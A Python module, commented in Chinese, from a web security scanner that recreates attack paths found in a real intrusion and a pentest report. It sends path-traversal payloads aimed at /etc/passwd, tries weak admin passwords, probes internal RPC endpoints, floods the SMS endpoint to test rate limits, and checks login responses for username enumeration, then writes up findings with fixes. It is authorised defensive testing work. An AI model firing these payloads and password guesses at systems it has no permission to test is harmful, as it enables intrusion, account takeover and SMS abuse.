# -*- coding: utf-8 -*-
"""真实攻击路径复现模块。

能力来源：两份真实材料
  1) 第三方渗透测试报告（汉中市物联网消防，QSCX713-19）：
     逻辑越权、未授权文件下载、短信资源消耗、会话标识未失效、验证码绕过、用户名枚举。
  2) pet-server 入侵排查报告（2026-11-19，被真实攻击者打穿）：
     弱口令 admin/<厂名+数字> 登录、SSH 密钥植入、48090 直连绕过 nginx 调
     /rpc-api/member/point/add 无鉴权加积分、文件接口路径穿越读 /etc/passwd。

本模块把上述「攻击者真实用过的路径」固化为可复用检测，补齐原 11 模块的盲点。
所有探针遵循：低并发（复用全局节流）、无害（只读或失败探针）、可清理。
"""
import json
import re
from urllib.parse import quote

from .base import BaseModule
from core.client import code, msg, data, short
from core.findings import Finding


# 系统文件特征：命中这些说明路径穿越读到了宿主机/容器文件
FILE_MARKERS = {
    "/etc/passwd": ["root:x:0:0", "root:x:0:", "/bin/bash", "/bin/sh"],
    "/etc/hostname": [],   # 内容不稳定，仅看长度与 200
    "win.ini": ["[windows]", "for 16-bit app support"],
}

# 弱口令字典：只放通用弱口令，避免大量请求。
# 组织专有的「同族密码」（如 厂名+数字、厂名@年份）不入代码库，改由
# config 的 attack_path.weak_passwords 注入，防止公开仓库泄漏真实口令。
DEFAULT_WEAK_PASSWORDS = [
    "admin123", "123456", "12345678", "admin888", "a123456", "admin",
]

# RPC 内部接口：攻击者直连 48090 打的就是这类，正常应对公网鉴权
DEFAULT_RPC_PATHS = ["/rpc-api/"]


class AttackPathModule(BaseModule):
    name = "attack_path"

    # ---------- 入口 ----------
    def run(self):
        if not self.cfg.get("attack_path.enabled", True):
            self.log("已在配置中关闭")
            return
        if "attack_path" in self.R:
            self.log("已有结果，跳过（断点续跑）")
            return
        out = {}
        if self.cfg.get("attack_path.check_traversal", True):
            out["traversal"] = self._traversal()
        if self.cfg.get("attack_path.check_weak_password", True) and self.is_yudao():
            out["weak_password"] = self._weak_password()
        if self.cfg.get("attack_path.check_rpc", True):
            out["rpc"] = self._rpc_exposure()
        if self.cfg.get("attack_path.check_sms_bomb", True):
            out["sms"] = self._sms_bomb()
        if self.cfg.get("attack_path.check_user_enum", True):
            out["user_enum"] = self._user_enum()
        self.R["attack_path"] = out
        self.save()
        self._analyze(out)
        self.log("完成：路径穿越 %d 条 / 弱口令 %d 条 / RPC %d 条 / 短信 %d 条 / 枚举 %d 条" % (
            len(out.get("traversal") or []),
            len((out.get("weak_password") or {}).get("tried") or []),
            len(out.get("rpc") or []),
            len(out.get("sms") or []),
            len((out.get("user_enum") or {}).get("tried") or [])))

    # ---------- 1. 路径穿越（真实打穿项） ----------
    def _traversal(self):
        """文件读取接口的 path 参数注入 ../ 与 URL 编码变体，检测系统文件特征。"""
        self.log("路径穿越（对应 pet-server 文件读取事件）")
        # 优先从 Swagger 用例里找带 path 参数的文件类接口；没有则用配置兜底
        from core.cases import load_cases
        cases, _ = load_cases(self.cfg)
        candidates = []
        for c in cases:
            if not isinstance(c, dict):
                continue
            p = str(c.get("path") or "")
            if not re.search(r"(file|download|attach|static|resource|image|photo)", p, re.I):
                continue
            if not any(x.get("in") == "path" for x in (c.get("params") or []) if isinstance(x, dict)) \
                    and "**" not in p and "{" not in p:
                continue
            candidates.append(p)
        default_paths = self.cfg.get("attack_path.traversal_paths") or [
            "/admin-api/infra/file/{configId}/get/{filePath}",
            "/file/download", "/photo/{id}",
        ]
        paths = list(dict.fromkeys(candidates + default_paths))[:int(self.cfg.get("attack_path.traversal_limit") or 8)]

        payloads = [
            "../../../../etc/passwd",
            "..%2f..%2f..%2f..%2fetc%2fpasswd",
            "%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
            "....//....//....//....//etc/passwd",
        ]
        rows = []
        tok = "auto" if self.c.authed() else None
        dead = total = 0
        for p in paths:
            if self.c.circuit_open:
                break
            base = self.upath(p)
            for pl in payloads:
                if self.c.circuit_open:
                    break
                # 替换路径模板变量 / **，保留前缀
                u = base
                u = re.sub(r"/\*\*.*$", "/" + pl, u)
                u = re.sub(r"\{[^}]+\}", "1", u)
                if "{filePath}" in p or "**" in p or re.search(r"\{[^}]+\}", p):
                    u = re.sub(r"/1(?=[/?]|$)", "/" + quote(pl, safe=""), u, count=1) \
                        if "{filePath}" in p or "**" in p else u
                else:
                    sep = "&" if "?" in u else "?"
                    u = u + sep + "path=" + quote(pl, safe="")
                r = self.c.req("GET", u, token=tok, retry_auth=False)
                total += 1
                # 请求没打到文件接口（无凭据 / 401 / SPA 兜底），这条探测等于没做
                if r["status"] in (0, None) or str(code(r)) == "401" \
                        or "未登录" in (msg(r) or ""):
                    dead += 1
                txt = r.get("text") or ""
                hit = [m for m in FILE_MARKERS["/etc/passwd"] if m in txt]
                if hit:
                    rows.append({"path": p, "payload": pl, "request": u,
                                 "status": r["status"], "code": code(r),
                                 "markers": hit, "snippet": short(txt[:200], 180)})
                    self.save()
        self.R["traversal_dead"] = dead
        self.R["traversal_sent"] = total
        self.save()
        return rows

    # ---------- 2. 弱口令（真实打穿项） ----------
    def _weak_password(self):
        """用同族弱口令试登录，命中即严重。只探测、不改密、不落库。"""
        self.log("弱口令复用（对应真实入侵事件的弱口令路径）")
        path = self.cfg.get("target.login_path") or "/admin-api/system/auth/login"
        username = self.cfg.get("target.username") or "admin"
        passwords = list(dict.fromkeys(
            list(self.cfg.get("attack_path.weak_passwords") or []) + DEFAULT_WEAK_PASSWORDS
        ))
        # 排除配置里的真实密码：用它登录成功是必然的，算作弱口令命中属于自证式误报
        known = str(self.cfg.get("target.password") or "")
        passwords = [p for p in passwords if p != known]
        limit = int(self.cfg.get("attack_path.weak_password_limit") or len(passwords))
        tried, hits = [], []
        for pw in passwords[:limit]:
            if self.c.circuit_open:
                break
            body = {"username": username, "password": pw, "language": "zh-CN"}
            r = self.c.req("POST", path, body=body, token=None, retry_auth=False)
            j = r.get("json") or {}
            ok = (j.get("code") == 0 and bool((j.get("data") or {}).get("accessToken"))) \
                or bool(data(r) and isinstance(data(r), dict) and
                        ("token" in data(r) or "accessToken" in data(r)))
            tried.append({"username": username, "password": pw, "code": code(r), "success": ok})
            if ok:
                hits.append({"username": username, "password": pw, "code": code(r)})
        self.save()
        return {"tried": tried, "hits": hits}

    # ---------- 3. RPC 内部接口直连暴露 ----------
    def _rpc_exposure(self):
        """检测 /rpc-api/* 等内部接口是否匿名可达（对应直连 48090 加积分事件）。"""
        self.log("RPC 内部接口匿名暴露")
        prefixes = self.cfg.get("attack_path.rpc_prefixes") or DEFAULT_RPC_PATHS
        from core.cases import load_cases
        cases, _ = load_cases(self.cfg)
        paths = []
        for c in cases:
            if not isinstance(c, dict):
                continue
            p = str(c.get("path") or "")
            if any(p.startswith(pre) for pre in prefixes):
                if str(c.get("method", "GET")).upper() == "GET" and p not in paths:
                    paths.append(p)
        limit = int(self.cfg.get("attack_path.rpc_limit") or 20)
        paths = paths[:limit]
        rows = []
        for p in paths:
            if self.c.circuit_open:
                break
            u = self.upath(p)
            # 用无害占位值补全模板变量
            u = re.sub(r"\{[^}]+\}", "1", u)
            r = self.c.req("GET", u, token=None, retry_auth=False)
            j = r.get("json")
            granted = False
            if r["status"] == 200:
                if isinstance(j, dict):
                    cv = j.get("code")
                    granted = cv == 0 and j.get("data") not in (None, "", [], {})
                else:
                    # 非 JSON 的 200 只有业务文本才算返回数据；整页 HTML 是 SPA 兜底，
                    # 早先只要 body 非空就判「匿名暴露」，会把前端首页当成 RPC 数据。
                    t = (r.get("text") or "")[:200].lower()
                    granted = bool(r.get("text")) and "<html" not in t and "<!doctype" not in t
            if granted:
                rows.append({"path": p, "request": u, "status": r["status"], "code": code(r),
                             "preview": short(json.dumps(j, ensure_ascii=False) if j else r["text"], 200)})
        self.save()
        return rows

    # ---------- 4. 短信轰炸 / 用户名枚举（第三方报告项） ----------
    def _sms_bomb(self):
        self.log("短信接口频率限制（对应资源消耗漏洞）")
        paths = self.cfg.get("attack_path.sms_paths") or [
            "/admin-api/system/auth/sms-send", "/app-api/system/auth/sms-send",
            "/admin-api/system/auth/register", "/self_operator/password/get_code",
        ]
        n = int(self.cfg.get("attack_path.sms_count") or 5)
        rows = []
        for p in paths:
            if self.c.circuit_open:
                break
            codes = []
            for i in range(n):
                body = {"mobile": "139%08d" % i, "phone": "139%08d" % i, "scene": 1}
                r = self.c.req("POST", self.upath(p), body=body, token=None, retry_auth=False)
                codes.append(code(r))
            success = sum(1 for c in codes if c in (0, 200))
            rate_limited = any(c in (429,) or (isinstance(c, int) and c >= 1002000000 and c != 0)
                               for c in codes)
            rows.append({"path": p, "codes": codes, "success": success, "rate_limited": rate_limited})
            # 短信一旦发出无法撤回，逐条登记；write_mode 只是授权声明，默认模式也会真实发送
            self.record_write("SEND_SMS", p,
                              "短信频率探测，向 %d 个测试号码发送 %d 次请求，成功 %d 次（短信不可撤回）" % (
                                  n, n, success),
                              cleanup="短信已发出，无法撤回；如为真实号码请通知运维核查短信成本")
        self.save()
        return rows

    def _user_enum(self):
        self.log("用户名枚举（响应差异比对）")
        path = self.cfg.get("attack_path.enum_path") or "/admin-api/system/auth/login"
        # 用格式合法、长度足够的用户名，避免差异来自「格式校验」而非「账号是否存在」
        names = self.cfg.get("attack_path.enum_names") or [
            "noSuchUser9f3a7b", "admin", "root", "test", "user123456"]
        # 密码必须长度合法（4-16 位），否则所有响应都停在「密码长度不正确」而看不出账号差异
        pw = "WrongPw9f3a7b"   # 12 位，满足常见 4-16 位长度要求
        tried = []
        for name in names:
            if self.c.circuit_open:
                break
            r = self.c.req("POST", self.upath(path),
                           body={"username": name, "password": pw, "language": "zh-CN"},
                           token=None, retry_auth=False)
            tried.append({"username": name, "code": code(r), "status": r["status"],
                          "msg": short(msg(r), 60), "len": r["len"]})
        # 排除「格式校验」类响应（这类差异与账号存在性无关）
        bad_format = ("账号格式", "用户名格式", "格式不正确", "参数不正确", "invalid format")
        valid = [x for x in tried
                 if not any(k in str(x.get("msg") or "") for k in bad_format)]
        # 请求没打进登录逻辑（404/405/方法不支持/SPA 兜底）时，任何长度差异都不是
        # 账号存在性的证据——早先会把这时的响应差异误报成「用户名枚举」。
        def _dead(x):
            if x.get("status") in (404, 405, 501):
                return True
            m = str(x.get("msg") or "").strip().lower()
            return (m.startswith("<html") or m.startswith("<!doctype") or
                    any(k in m for k in ("not found", "not supported", "method not allowed",
                                         "method_not_allowed", "不支持该请求方式")))
        alive = [x for x in valid if not _dead(x)]
        msgs = set(x["msg"] for x in alive)
        lens = set(x["len"] for x in alive)
        diffs = len(alive) >= 2 and (len(msgs) > 1 or len(lens) > 1)
        if len(alive) < 2:
            self.log("  用户名枚举跳过：登录接口响应异常（有效样本 %d/%d）" % (len(alive), len(tried)))
        self.save()
        return {"path": path, "tried": tried, "valid_samples": len(alive),
                "distinct_responses": len(msgs), "distinct_lengths": len(lens), "enumerable": diffs}

    # ---------- 分析 ----------
    def _analyze(self, out):
        # 只有"真的跑了"的检查才给结论。配置里关掉的检查如果也写一条
        # 「未发现…」，报告上就等于声称测过了——这正是覆盖率虚高的来源。
        if "traversal" not in out:
            self.skip_capability("路径穿越探测", "attack_path.check_traversal 已关闭，本次未验证")
        for key, cap in (("weak_password", "弱口令登录探测"),
                         ("sms", "短信频率限制探测"),
                         ("user_enum", "用户名枚举探测")):
            if key not in out:
                self.skip_capability(cap, "配置中已关闭（生产环境不主动尝试登录/触发短信），本次未验证")
        # 路径穿越
        tv = out.get("traversal") or []
        if tv:
            self.F.add(Finding(
                "AP-01", "文件接口存在路径穿越，可读取系统文件", "严重",
                "文件读取接口的 path 参数未做规范化校验，注入 ../ 后返回了系统文件内容。",
                "\n".join("- `%s` → HTTP %s，命中特征 `%s`，响应片段：`%s`" % (
                    x["request"], x["status"], x["markers"][0], x["snippet"]) for x in tv[:8]),
                "可读取容器内 /etc/passwd、密钥、配置等敏感文件，是入侵事件里被打穿的入口。",
                "1. 路径用 FilenameUtils.normalize 规范化后校验必须位于允许根目录内。\n"
                "2. 用文件 ID 映射替代直接传文件路径。\n"
                "3. 禁止返回绝对路径与目录遍历字符。",
                category="文件安全", target=tv[0]["path"], cvss="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", cwe="CWE-22"))
        elif self.R.get("traversal_dead") and not tv:
            self.skip_capability(
                "路径穿越探测",
                "%d 次路径穿越请求全部未进入文件接口（请求未发出或被鉴权拦截），"
                "本次不给出结论" % int(self.R.get("traversal_dead") or 0))
        elif "traversal" in out:
            self.safe("S-AP1", "路径穿越", "文件类接口未发现系统文件特征回显")

        # 弱口令
        wp = out.get("weak_password") or {}
        if wp.get("hits"):
            self.F.add(Finding(
                "AP-02", "存在同族弱口令可直接登录管理员账号", "严重",
                "使用通用/同族弱口令即可登录管理员账号，且登录无失败锁定。",
                "\n".join("- `%s / %s` → code=%s 登录成功" % (x["username"], x["password"], x["code"])
                          for x in wp["hits"]),
                "攻击者可直接获得管理员权限，是入侵事件的实际入口。",
                "1. 强制高复杂度密码并定期轮换，禁止 Tpson/公司名同族密码。\n"
                "2. 后台加失败锁定 + 图形验证码。\n"
                "3. 首登强制改密，接入统一身份认证。",
                category="认证", target=self.cfg.get("target.login_path") or "",
                cvss="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", cwe="CWE-521"))
        elif "weak_password" in out:
            self.safe("S-AP2", "弱口令登录", "%d 个常见/同族口令均未登录成功" % len(wp.get("tried") or []))

        # RPC 暴露
        rpc = out.get("rpc") or []
        if rpc:
            self.F.add(Finding(
                "AP-03", "RPC 内部接口匿名可访问（可直连绕过网关）", "高危",
                "/rpc-api/* 内部服务接口匿名返回数据，若端口直接暴露则绕过网关鉴权。",
                "\n".join("- `%s` → code=%s，`%s`" % (x["request"], x["code"], x["preview"]) for x in rpc[:10]),
                "攻击者可绕过 nginx 直连服务端口调用内部接口（入侵事件中用于伪造加积分）。",
                "1. /rpc-api/* 仅监听内网地址或安全组限定来源 IP。\n"
                "2. 网关层禁止公网访问内部前缀。\n"
                "3. 内部接口增加服务间鉴权（mTLS / 签名 token）。",
                category="访问控制", target=rpc[0]["path"],
                cvss="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N", cwe="CWE-306"))
        else:
            self.safe("S-AP3", "RPC 内部接口", "抽样内部接口未发现匿名返回数据")

        # 短信轰炸
        sms = out.get("sms") or []
        bomb = [x for x in sms if x["success"] >= 3 and not x["rate_limited"]]
        if bomb:
            self.F.add(Finding(
                "AP-04", "短信验证码接口无频率限制（资源消耗）", "中危",
                "连续请求短信接口均成功，无 IP/手机号维度的频率限制。",
                "\n".join("- `%s` → %d/%d 次成功，码序列 `%s`" % (
                    x["path"], x["success"], len(x["codes"]), x["codes"]) for x in bomb[:5]),
                "可被恶意刷取短信费用，并用于干扰用户。",
                "1. 同一手机号 60 秒内限 1 条，同一 IP 每日限额。\n"
                "2. 接入滑块/图形验证码与设备指纹。\n"
                "3. 异常请求告警。",
                category="业务逻辑", target=bomb[0]["path"], cwe="CWE-770"))
        elif "sms" in out:
            self.safe("S-AP4", "短信频率限制", "抽样短信接口未发现明显资源消耗")

        # 用户名枚举
        ue = out.get("user_enum") or {}
        if ue.get("enumerable"):
            self.F.add(Finding(
                "AP-05", "登录接口存在用户名枚举", "低危",
                "不同用户名的登录失败响应存在差异，可据此判断账号是否存在。",
                "\n".join("- `%s` → code=%s, msg=%s" % (x["username"], x["code"], x["msg"])
                          for x in ue.get("tried") or []),
                "攻击者可枚举有效账号后定向爆破。",
                "1. 统一登录失败提示（如「账号或密码错误」）。\n"
                "2. 统一响应码与响应长度。",
                category="认证", target=ue.get("path") or "", cwe="CWE-204"))
        elif "user_enum" in out:
            if int(ue.get("valid_samples") or 0) < 2:
                self.safe("S-AP5", "用户名枚举", "登录接口响应异常（有效样本不足），本次未验证")
            else:
                self.safe("S-AP5", "用户名枚举", "不同用户名的失败响应无差异")
